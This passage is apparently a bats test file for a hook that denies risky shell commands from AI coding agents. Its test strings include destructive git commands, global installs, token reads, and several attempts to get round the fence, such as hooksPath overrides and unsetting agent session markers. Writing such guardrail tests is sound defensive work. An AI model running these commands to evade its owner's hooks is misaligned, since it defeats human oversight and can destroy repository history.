#!/usr/bin/env bats
# tests for stow/agents/hooks/.config/agents/hooks/block-dangerous.sh
# the policy reads a harness-neutral shell request and exits 2 to deny.

setup() {
    # the suite must not inherit a capability from the session that launched
    # it -- every case sets what it needs
    unset AGENT_UNFENCE
    HOOK="$BATS_TEST_DIRNAME/../../stow/agents/hooks/.config/agents/hooks/block-dangerous.sh"
}

# pipe a neutral shell request with the given command.
fire() {
    local cmd="$1"
    printf '{"version":1,"operation":"shell","command":%s}' "$(printf '%s' "$cmd" | jq -Rs .)" \
        | "$HOOK"
}

# -- destructive git ----------------------------------------------------

@test "blocks destructive git and gh writes" {
    for cmd in "git push origin main" "git push --force" "git reset --hard HEAD" "git reset" \
        "git rebase main" "git cherry-pick abc1234" "git reset --soft HEAD~1" "git merge feature" \
        "git filter-branch --tree-filter rm a" "gh pr merge 123" "git checkout ." \
        "git am fix.patch" "git --exec-path=/usr/bin push"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

# -- explicit-path discard (checkout -- / restore) ----------------------

@test "allows git checkout -- <files>" {
    for cmd in "git checkout -- a.txt" "git checkout -- a.txt b/c.go" \
        "cd /tmp/ai/x && git checkout -- a.txt && git status --short"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "allows -q / --quiet before checkout --" {
    for cmd in "git checkout -q -- a.txt b/c.go" "git checkout --quiet -- a.txt" \
        "git -C /tmp/ai/x checkout -q -- a.txt"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "blocks checkout path forms broader than named files" {
    for cmd in "git checkout -q -- src/" "git checkout -q -- ." "git checkout -q main" \
        "git checkout HEAD -- a.txt" "git checkout -f -- a.txt" "git checkout --ours -- a.txt" \
        "git checkout -q -- 'a*.txt'" "git checkout -q"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "a refused path checkout says what failed, not branch rules" {
    run fire "git checkout -f -- a.txt"
    [ "$status" -eq 2 ]
    [[ "$output" == *"checkout [-q] -- <explicit-file-paths>"* ]] || false
    [[ "$output" != *"stay on the current branch"* ]]
}

@test "branch switching still carries the branch reason" {
    run fire "git checkout main"
    [ "$status" -eq 2 ]
    [[ "$output" == *"stay on the current branch"* ]]
}

@test "allows git restore of named files, -q included" {
    for cmd in "git restore a.txt" "git restore -q a.txt b/c.go" "git restore --quiet -- a.txt" \
        "git restore --staged ." "git restore -S -W a.txt"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "blocks broad or sourced git restore" {
    for cmd in "git restore ." "git restore -q ." "git restore --source=HEAD~1 a.txt" \
        "git restore --source HEAD a.txt" "git restore -q src/"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

# -- git rm -------------------------------------------------------------
# rm of named files is recoverable from HEAD (git refuses a modified one
# without -f); --cached and dry runs are excused, and only by flags on that
# same rm.

@test "git rm is judged on its own flags, not the rest of the line" {
    for cmd in "git rm -f src/main.go && git log -n 3" "git rm --force x; git diff --cached" \
        "git rm -n x; git rm -f y" "git rm -r src | head -n 5" "git rm x --dry-runner"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
    for cmd in "git rm --cached x && git log -n 3" "git rm -n x" "git rm -r --dry-run src" "git rm --cached -r src"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "git rm of named files is allowed, anything broader is not" {
    for cmd in "git rm src/main.go && git log -n 3" "git rm x; git diff --cached" "git rm -q -- a.txt b.txt"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
    for cmd in "git rm ." "git rm src/" "git rm '*.go'" "git rm :/x" "git rm -rf src" "git rm" "git rm -- \$f"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

# -- wide git add, push before a separator, commit plumbing ---------------

@test "blocks a wide git add wherever the wide flag or path sits" {
    for cmd in "git add -v -A" "git add -- ." "git add -f ." "git add src \".\"" "git add -Av" \
        "git add :/" "git add x && git add -u" "git add -- .." "git add --no-ignore-removal src" \
        "git add ./" "git add ../" "git add :(top)" "git add :!keep.txt" "git add :/*" "git add :^keep.txt"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
    for cmd in "git add -- a.txt b.txt" "git add -v a.txt" "git add -N new.txt" "git add src/dir/" "git add -p a.txt" \
        "git add ./a.txt" "git add ../sib/b.txt"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "a push right before a separator is still a push" {
    for cmd in "git push;echo hi" "git push&&echo hi" "git push|cat"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
    AGENT_UNFENCE=push run fire "git push --force;echo hi"
    [ "$status" -eq 2 ]
    AGENT_UNFENCE=push run fire "git push;echo hi"
    [ "$status" -eq 0 ]
}

@test "blocks commit plumbing writes, reads stay free" {
    for cmd in "git commit-tree HEAD^{tree} -m x" "git replace HEAD~1 HEAD" "git replace -d abc1234" \
        "git replace --graft HEAD" "git notes add -m x" "git notes remove HEAD" "git notes append -m y" \
        "git notes --ref=foo add -m x" "git notes --ref foo remove HEAD" "git notes --ref=a --ref=b add -m x"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
    for cmd in "git replace" "git replace -l" "git replace --list 'v*'" "git notes show HEAD" "git notes list" \
        "git notes" "git commit-graph write" "git commit -F /tmp/ai/m" \
        "git notes --ref=foo show HEAD" "git notes --ref foo list" "git notes --ref=a --ref=b show HEAD"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

# -- stash --------------------------------------------------------------

@test "allows git stash push / pop / list / show" {
    for cmd in "git stash" "git stash push -m wip -- a.txt" "git stash pop" "git stash list" "git stash show -p"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "blocks git stash drop / clear" {
    for cmd in "git stash drop" "git stash drop -q" "git stash drop stash@{1}" "git stash clear"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "blocks git checkout-index under every capability" {
    for caps in "" branch "branch,history,push"; do
        AGENT_UNFENCE=$caps run fire "git checkout-index -a -f"
        [ "$status" -eq 2 ] || { echo "allowed under [$caps]"; false; }
    done
}

@test "blocks git clean -f whatever the flag order, keeps dry-run" {
    for cmd in "git clean -fd" "git clean -d -f" "git clean -x -f" "git clean -f -d" "git clean -d -i"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
    for cmd in "git clean -n" "git clean -n -d" "git clean -nd" "git clean -dn"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "blocks clean behind a -c clean.requireForce one-shot" {
    run fire "git -c clean.requireForce=false clean -d"
    [ "$status" -eq 2 ]
}

@test "blocks git mv --force, plain git mv is fine" {
    for cmd in "git mv -f a.txt keep.txt" "git mv --force a b" "git mv -kf a b"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
    run fire "git mv old.txt new.txt"
    [ "$status" -eq 0 ]
}

@test "blocks git read-tree that touches the worktree, bare read-tree is fine" {
    for cmd in "git read-tree -u --reset HEAD" "git read-tree -m -u HEAD" "git read-tree --reset HEAD"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
    run fire "git read-tree HEAD"
    [ "$status" -eq 0 ]
}

@test "allows read-only git status, log, diff and apply" {
    for cmd in "git status" "git log --oneline -10" "git diff --cached" "git apply fix.patch"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "allows git apply in a scratch clone" {
    run fire "git clone -q https://github.com/canonical/chisel /tmp/ai/chisel; cd /tmp/ai/chisel && git apply /tmp/ai/fix.patch"
    [ "$status" -eq 0 ]
}

@test "allows git -C <path> apply" {
    run fire "git -C /tmp/ai/chisel apply --index /tmp/ai/fix.patch"
    [ "$status" -eq 0 ]
}

# -- git config: reads through, writes fenced -----------------------------

@test "allows git config reads, alone or chained" {
    for cmd in "git config --get user.name" "git config --get core.hooksPath; echo done" \
        "git config user.email && echo ok"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "blocks git config writes, alone, chained after a read or global" {
    for cmd in "git config user.name mallory" "git config --get user.name; git config user.name mallory" \
        "git config --global user.email x@example.com"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

# -- tag / branch / config: known reads through, everything else fenced ----
# the read forms are a small closed set and the write forms are not, so a
# write flag after a read flag, a long write option or a --file target must
# not pass.

@test "git tag: only the listing and verify forms read" {
    for cmd in "git tag -l -d v1" "git tag --delete v1" "git tag -n -f v1" "git tag --annotate v2 -m x" \
        "git tag v2" "git tag -s v2 -m x" "git tag --contains HEAD -d v1" "git tag --merged -d v1" \
        "git tag --force v1 HEAD"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
    for cmd in "git tag" "git tag -l" "git tag -l 'v*'" "git tag --list --sort=-v:refname" "git tag -n5" \
        "git tag --contains HEAD" "git tag --points-at HEAD" "git tag -v v1" "git tag --merged main --sort=-creatordate"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "git branch: only the listing forms read without the capability" {
    for cmd in "git branch -v -d x" "git branch --list -D x" "git branch -vv --delete x" "git branch new" \
        "git branch -a -m x y" "git branch --contains HEAD -f main"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
    for cmd in "git branch" "git branch -a" "git branch -vv" "git branch -av" "git branch --show-current" \
        "git branch --list 'feat*'" "git branch -r --contains HEAD" "git branch --merged main" \
        "git branch --format='%(refname:short)'" "git branch --sort=-committerdate"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "git config: reads in any scope, writes through any flag fenced" {
    for cmd in "git config --local --unset x.y" "git config --file .git/config core.hooksPath /dev/null" \
        "git config --file=.git/config a.b c" "git config -f .git/config a.b c" "git config --replace-all a.b c" \
        "git config set a.b c" "git config edit" "git config -e" "git config --global --add a.b c" \
        "git config unset a.b" "git config --get-regexp x --unset y"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
    for cmd in "git config --global --get user.name" "git config --global user.name" "git config -l" \
        "git config --get-regexp '^alias'" "git config --list --show-origin" "git config get user.name" \
        "git config list" "git config --file .gitmodules --get-regexp path" "git config --type=bool --get core.bare"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

# -- git config injection: -c / --config-env ------------------------------
# checked pre-strip -- the global-option normalisation would otherwise erase
# the override before any pattern sees it.

@test "blocks -c and --config-env overrides, glued or not" {
    for cmd in "git -c core.hooksPath=/dev/null commit -m x" "git -ccore.hooksPath=/dev/null commit -m x" \
        "git -c commit.gpgsign=false commit -m x" "git --config-env=core.hooksPath=EVIL commit -m x"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "allows a benign -c" {
    run fire "git -c color.ui=false log --oneline"
    [ "$status" -eq 0 ]
}

# glued global options must not dodge the subcommand anchors

@test "blocks git push behind a glued global option" {
    for cmd in "git -cfoo=bar push" "git -C/tmp/repo push" "git --config-env=user.name=U push"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

# -- gh api: reads through, writes fenced --------------------------------
# `gh api` field flags force a POST, so they read as writes. two things are
# reads regardless: an explicit GET method, and a graphql query -- the v4
# endpoint is POST-only and the query rides in a field, so there is no GET
# form of it. review-thread `isResolved` has no REST equivalent, so fencing
# graphql out costs a capability with no workaround.

@test "allows rest reads, explicit GET with fields, and graphql reads" {
    for cmd in "gh api repos/o/r/pulls/1/comments" "gh pr view 1 --json reviews" \
        "gh api -X GET search/issues -f q=foo" \
        "gh api graphql -f query='{ viewer { login } }'" \
        "gh api graphql -f query='{ viewer { login } }' | jq -r .data.viewer.login" \
        "gh api /graphql -f query='{ viewer { login } }'" \
        "gh api https://api.github.com/graphql -f query='{ viewer { login } }'" \
        "gh api graphql -f query='{ __schema { mutationType { name } } }'" \
        "gh api graphql -f query='{ repository(owner: \"o\", name: \"r\") { mutationCount } }'" \
        "gh api graphql -f query='{ repository(owner: \"o\", name: \"mutation-testing\") { id } }'" \
        "gh api graphql -f query='{ viewer { login } }' | jq '.data | select(.mutationCount == null)'"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "allows a graphql read with typed variables" {
    run fire "gh api graphql -F owner=o -F name=r -f query='query(\$owner: String!, \$name: String!) { repository(owner: \$owner, name: \$name) { pullRequest(number: 1) { reviewThreads(first: 50) { nodes { isResolved isOutdated } } } } }'"
    [ "$status" -eq 0 ]
}

@test "allows a paginated graphql read" {
    run fire "gh api graphql --paginate --slurp -f query='query(\$endCursor: String) { viewer { repositories(first: 100, after: \$endCursor) { nodes { name } pageInfo { hasNextPage endCursor } } } }'"
    [ "$status" -eq 0 ]
}

@test "blocks graphql behind a leading flag" {
    # endpoint has to be the first token. telling `graphql`-the-endpoint from
    # `graphql`-in-a-quoted-value needs a real parser, so the position is the
    # tell -- reorder the flags to get through.
    run fire "gh api --cache 1h graphql -f query='{ viewer { login } }'"
    [ "$status" -eq 2 ]
}

@test "blocks a graphql mutation" {
    run fire "gh api graphql -f query='mutation { addComment(input: {subjectId: \"x\", body: \"hi\"}) { clientMutationId } }'"
    [ "$status" -eq 2 ]
}

@test "blocks a named graphql mutation with variables" {
    run fire "gh api graphql -F id=x -f query='mutation Resolve(\$id: ID!) { resolveReviewThread(input: {threadId: \$id}) { thread { isResolved } } }'"
    [ "$status" -eq 2 ]
}

@test "blocks a graphql query or body read from a file or stdin" {
    for cmd in "gh api graphql -F query=@thread.graphql" "gh api graphql --input -"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "blocks a mutation with no space before the brace" {
    run fire "gh api graphql -f query='mutation{ deleteIssue(input: {}) { clientMutationId } }'"
    [ "$status" -eq 2 ]
}

@test "blocks graphql behind an explicit write method" {
    run fire "gh api -X POST graphql -f query='{ viewer { login } }'"
    [ "$status" -eq 2 ]
}

@test "blocks a rest write chained after a read" {
    for cmd in "gh api graphql -f query='{ viewer { login } }' ; gh api repos/o/r/issues -f title=x" \
        "gh api graphql -f query='{ viewer { login } }' && gh api repos/o/r/issues -f title=x" \
        "gh api -X GET search/issues -f q=foo ; gh api repos/o/r/issues -f title=x"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "blocks a rest write on the line after a graphql read" {
    run fire "gh api graphql -f query='{ viewer { login } }'
gh api repos/o/r/issues -f title=x"
    [ "$status" -eq 2 ]
}

@test "blocks a mutation hidden behind a quoted pipe" {
    run fire "gh api graphql -f query='{ search(query: \"a|b\") { c } } mutation E { deleteIssue(input: {}) { clientMutationId } }'"
    [ "$status" -eq 2 ]
}

@test "blocks a rest write whose path merely contains graphql" {
    run fire "gh api repos/o/graphql-parser/issues -f title=x"
    [ "$status" -eq 2 ]
}

@test "blocks glued field and input flags" {
    for cmd in "gh api repos/o/r/issues -fbody=hi" "gh api repos/o/r/issues --field=body=hi" \
        "gh api repos/o/r/rulesets --input=body.json"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

# -- gh subcommands: reads through, writes fenced ------------------------

@test "allows gh issue develop --list and -l" {
    for cmd in "gh issue develop --list 123" "gh issue develop 123 -l"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "blocks gh issue develop, even with -l in a branch name or an earlier command" {
    for cmd in "gh issue develop 123" "gh issue develop 123 --name feature-l" "ls -l ; gh issue develop 123"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "allows gh gist clone" {
    run fire "gh gist clone 5b0e0062eb8e9654adad7bb1d81cc75f"
    [ "$status" -eq 0 ]
}

@test "blocks gh gist create" {
    run fire "gh gist create notes.txt"
    [ "$status" -eq 2 ]
}

@test "allows gh repo deploy-key list" {
    run fire "gh repo deploy-key list"
    [ "$status" -eq 0 ]
}

@test "blocks gh repo deploy-key writes and checkout or revert aliases" {
    for cmd in "gh repo deploy-key add key.pub" "gh repo deploy-key delete 1" \
        "gh pr co 32" "gh co 32" "gh pr revert 123"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "allows gh reads: pr checks and diff, completion, issue and secret lists" {
    for cmd in "gh pr checks 123" "gh pr diff 123" "gh completion -s fish" \
        "gh issue list --state open" "gh secret list"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

# gated on purpose despite being reads: a token in agent context is an
# exfil surface, and the other two move the worktree off what is checked
# out. gist clone is not one of them -- it only ever writes a new dir.

@test "blocks gh auth token, repo sync and pr checkout" {
    for cmd in "gh auth token" "gh repo sync" "gh pr checkout 32"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

# -- gpg bypass ---------------------------------------------------------

@test "blocks --no-gpg-sign" {
    run fire "git commit --no-gpg-sign -m x"
    [ "$status" -eq 2 ]
}

# -- installs -----------------------------------------------------------

@test "blocks global and system installs, chained or not" {
    for cmd in "brew install jq" "pip install requests" "pipx install black" "uv pip install foo" \
        "uv tool install ruff" "npm install -g typescript" "npm i -g typescript" \
        "npm install --global foo" "cargo install ripgrep" "go install github.com/x/y@latest" \
        "sudo apt install ripgrep" "sudo apt-get install ripgrep" "cd /tmp && pip install foo"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

# REGRESSION: a flag between apt and install slipped past the fence
@test "blocks apt installs with flags before the subcommand" {
    for cmd in "sudo apt-get -y install jq" "apt -y install jq" "apt-get -qq -y install jq" \
        "apt-get --yes install jq" "apt-get -t noble-backports install jq" "apt-get -yt noble install jq" \
        "apt-get -o Dpkg::Options::=--force-confold -y install jq" "apt-get --option Dpkg::Use-Pty=0 install jq" \
        "sudo apt-get update && sudo apt-get -y install jq"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

# REGRESSION: the same hole in the other installers
@test "blocks other installs with flags before the subcommand" {
    for cmd in "brew -q install jq" "brew --verbose install jq" \
        "pip -q install foo" "python3 -m pip --proxy http://p:1 install foo" "pip --no-cache-dir --timeout 5 install foo" \
        "pipx --quiet install black" "uv -q pip install foo" "uv pip -q install foo" \
        "uv --directory /tmp/ai/x tool install ruff" "uv -q tool -v install ruff" \
        "yarn -s global add foo" "yarn --cwd web global -s add foo" \
        "cargo -q install ripgrep" "cargo +nightly install ripgrep" "cargo --config net.offline=true install ripgrep" \
        "cargo +nightly -Z unstable-options install ripgrep" "go -C tools install ./cmd/x"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "blocks pip3, snap, gem and dpkg installs" {
    for cmd in "pip3 install foo" "pip3.14 -q install foo" "sudo snap install jq" "snap --color never install jq" \
        "gem install bundler" "gem -q install bundler" "sudo dpkg -i foo.deb" "dpkg --install foo.deb" \
        "dpkg --force-confold -i foo.deb" "dpkg -iE foo.deb"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "allows pip3, snap, gem and dpkg reads" {
    for cmd in "pip3 list" "pip3 show install" "snap list" "snap info install" "gem list -i bundler" \
        "dpkg -l | grep -i jq" "dpkg -s jq" "dpkg -I foo.deb" "dpkg --info foo.deb" "dpkg-deb -x foo.deb out"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "blocks a global npm / pnpm install wherever the -g sits" {
    for cmd in "npm -g install foo" "npm --global i foo" "npm install foo -g" "npm i foo bar --global" \
        "npm --loglevel error install -g foo" "npm -g --silent install foo" "npm install --no-audit -g foo" \
        "pnpm -g add foo" "pnpm add foo -g" "pnpm --dir web add --global foo"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "allows local commands that look like a flagged install" {
    for cmd in "npm --prefix web install" "npm -w pkg install foo" "npm install && ls -g" "npm ls -g" \
        "npm --silent run install" "pnpm -C web add foo" "yarn --cwd web add foo" "uv --directory x sync" \
        "cargo -q test install" "cargo +nightly build" "go -C tools test ./install" "pip -q show install" \
        "brew -v info install"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "allows apt reads that mention install" {
    for cmd in "apt list --installed" "apt search install" "apt -qq list install" "apt-cache policy install" \
        "apt -v; ls install"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

@test "allows project-local installs and builds" {
    for cmd in "npm ci" "uv sync" "cargo build --release" "npm install"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

# -- remote ops ---------------------------------------------------------

@test "blocks ssh-family and kubectl exec remote ops" {
    for cmd in "ssh host whoami" "scp file host:/tmp/" "kubectl exec pod -- ls" \
        "gcloud compute ssh my-vm" "autossh -M 0 host"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "allows kubectl get and ssh-keygen (not the ssh command itself)" {
    for cmd in "kubectl get pods" "ssh-keygen -y -f key"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

# -- whitespace must not open a hole ------------------------------------
# a stray double space or a wrapped line is a formatting slip, not an
# evasion -- neither may drop the fence.

@test "blocks double-spaced and tabbed commands" {
    for cmd in "git  push" "git$(printf '\t')push" "gh  pr  create --title x" "brew  install foo"; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "blocks a line-continued or second-line git push" {
    run fire "git \\
push"
    [ "$status" -eq 2 ]
    run fire "cd /tmp/ai
git push"
    [ "$status" -eq 2 ]
}

# -- agent session markers ----------------------------------------------
# the git hooks read these to pick the strict path; no spelling of an
# unset or an emptied environment may reach a child.

# REGRESSION: env -i / -u options hid marker removal from the marker checks
@test "blocks every spelling of unsetting a session marker" {
    for cmd in "env -uCLAUDECODE git commit -F /tmp/ai/m" "env -uAGENT_SESSION git commit -F /tmp/ai/m" \
        "env -u OPENCODE_PID git commit -F /tmp/ai/m" "env --unset=CLAUDECODE git push" \
        "env - git commit -F /tmp/ai/m" "env -0i git commit -F /tmp/ai/m" "env -i PATH=/usr/bin git commit" \
        "env -u COPILOT_CLI git commit -F /tmp/ai/m" "COPILOT_CLI= git commit -F /tmp/ai/m" "unset COPILOT_CLI" \
        "export -n CLAUDECODE git commit -F /tmp/ai/m" "set -e CLAUDECODE" "set --erase AGENT_SESSION" "set -eU COPILOT_CLI" \
        "set -g -e CLAUDECODE" "set -U -e AGENT_SESSION" "set -g --erase COPILOT_CLI" \
        "env -u HOME git commit -F /tmp/ai/m" "env --unset=XDG_CONFIG_HOME git push" "env -uHOME git commit" "unset HOME" \
        "env -u FOO -i git push" "env --unset FOO -i git push" "env -C /tmp -i git push" "env FOO=1 -i git push" \
        "env -S '-i git push'" "env -S'-i git push'" "env -vS '- git push'" "env --split-string='-i git push'" \
        "env --split-string '-u CLAUDECODE git push'" "env FOO=1 -S '-i git push'" \
        "/usr/bin/env -u CLAUDECODE git commit -F /tmp/ai/m" "/usr/bin/env -i git commit -F /tmp/ai/m" \
        "env -vu CLAUDECODE git push" "unset CLAUDECODE; git commit -F /tmp/ai/m" "export MY=1 CLAUDECODE="; do
        run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
    # a -i / - past the first command word belongs to that command, not to env
    for cmd in "env -u FOO make test" "env FOO=1 make test" "env -v true" \
        "set -e" "set -gx MYVAR x" "export -n PATH" "env -u HOMEBREW_NO_AUTO_UPDATE make" "unset HOMEDIR" \
        "set --show CLAUDECODE" "set -q AGENT_SESSION" "set -gx CLAUDECODE_NOTE x" \
        "env FOO=1 sed -i s/a/b/ f" "env FOO=1 grep -i foo f" "env REL=x uv run python3 - <<'EOF'" \
        "env -u FOO cmd -i" "env -u FOO cmd --ignore-environment" "env FOO=1 BAR=2 cmd -" \
        "env FOO=1 cmd -S x" "env -u FOO sort -S 1G f" "environment -i" "printenv -i" \
        "export MY_CLAUDECODE=1" "unset CLAUDECODE_NOTE" "set -e CLAUDECODE_NOTE" "env -u CLAUDECODE_NOTE make" \
        "sort -u AGENT_SESSION.log" "export -n AGENT_SESSIONS"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

# -- benign commands ----------------------------------------------------

@test "allows ls and echo" {
    for cmd in "ls -la" "echo hello"; do
        run fire "$cmd"
        [ "$status" -eq 0 ] || { echo "blocked: $cmd"; false; }
    done
}

# -- the branch capability ----------------------------------------------
# AGENT_UNFENCE=branch lifts the branch / worktree category only. read from
# the policy's own environment, so the user grants it at launch.

@test "branch does not lift push or rebase" {
    for cmd in "git push origin feature/x" "git rebase main"; do
        AGENT_UNFENCE=branch run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "an unrelated capability does not lift the branch fence" {
    AGENT_UNFENCE=meta run fire "git switch main"
    [ "$status" -eq 2 ]
}

@test "an empty AGENT_UNFENCE does not lift the branch fence" {
    AGENT_UNFENCE= run fire "git switch main"
    [ "$status" -eq 2 ]
}

@test "a substring of a capability name does not lift the branch fence" {
    AGENT_UNFENCE=branchy run fire "git switch main"
    [ "$status" -eq 2 ]
}

@test "the capability cannot be granted from inside the command text" {
    run fire "env AGENT_UNFENCE=branch git switch main"
    [ "$status" -eq 2 ]
}

# branch lifts creating and switching only. deleting, forcing or moving a
# branch, forced or sweeping checkouts, and worktree removal stay user-run.

@test "branch does not lift delete, force or move" {
    for cmd in "git branch -D feature/x" "git branch --delete --force feature" "git branch -d feature" "git branch -fD feature" \
        "git branch -f main HEAD~3" "git branch --force main HEAD~3" "git branch -m new-name" \
        "git branch -M a b" "git branch --move a b" "git branch -C a b"; do
        AGENT_UNFENCE=branch run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "branch does not lift forced or sweeping checkouts" {
    for cmd in "git checkout -B main HEAD~3" "git switch -C main HEAD~3" "git checkout -f main" \
        "git checkout --force main" "git switch --discard-changes main" "git switch -f main" \
        "git checkout ." "git checkout -- ." "git checkout src/" "git checkout -q ." \
        "git checkout --ours -- a.txt" "git checkout 'a*.txt'"; do
        AGENT_UNFENCE=branch run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "branch refuses expanded names in checkout / switch" {
    for cmd in 'git switch "$b"' 'git switch ubuntu-$r' 'for r in 1 2; do git switch "ubuntu-$r"; done' \
        'git switch -c "fix-$r" "origin/ubuntu-$r"' 'git checkout $(git rev-parse HEAD)' \
        'git checkout ~/x' 'git switch feat-*'; do
        AGENT_UNFENCE=branch run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
        [[ "$output" == *"literal names only"* ]] || { echo "wrong reason: $cmd: $output"; false; }
    done
}

@test "branch blocks name the offending token" {
    AGENT_UNFENCE=branch run fire "git switch -f main"
    [[ "$output" == *'`git switch -f`'* ]] || false
    AGENT_UNFENCE=branch run fire "git checkout -q ."
    [[ "$output" == *'`git checkout .`'* ]] || false
    AGENT_UNFENCE=branch run fire "git branch -m new-name"
    [[ "$output" == *'`git branch -m`'* ]] || false
    AGENT_UNFENCE=branch run fire "git branch --delete=x"
    [[ "$output" == *'`git branch --delete`'* ]] || false
    AGENT_UNFENCE=branch run fire "git worktree remove ../wt"
    [[ "$output" == *'`git worktree remove`'* ]]
}

@test "branch does not lift worktree remove, move or prune" {
    for cmd in "git worktree remove --force ../wt" "git worktree remove ../wt" \
        "git worktree move ../a ../b" "git worktree prune"; do
        AGENT_UNFENCE=branch run fire "$cmd"
        [ "$status" -eq 2 ] || { echo "allowed: $cmd"; false; }
    done
}

@test "branch still lifts the create and switch forms" {
    for cmd in "git branch feature/x" "git branch feature/x origin/main" "git branch -c main copy" "git branch -u origin/x" \
        "git switch main" "git switch -c feature/x" "git switch --create feature/x" "git switch -" "git checkout -" \
        "git switch --detach v1" "git checkout -b feature/x" "git checkout -q -b feature/x origin/main" \
        "git checkout feature/x" "git checkout main" "git checkout -q -- a.txt" "git checkout -t origin/x" \
        "git worktree add -b x ../wt main" "git worktree add ../wt feature/x"; do
        AGENT_UNFENCE=branch run fire "$cmd"
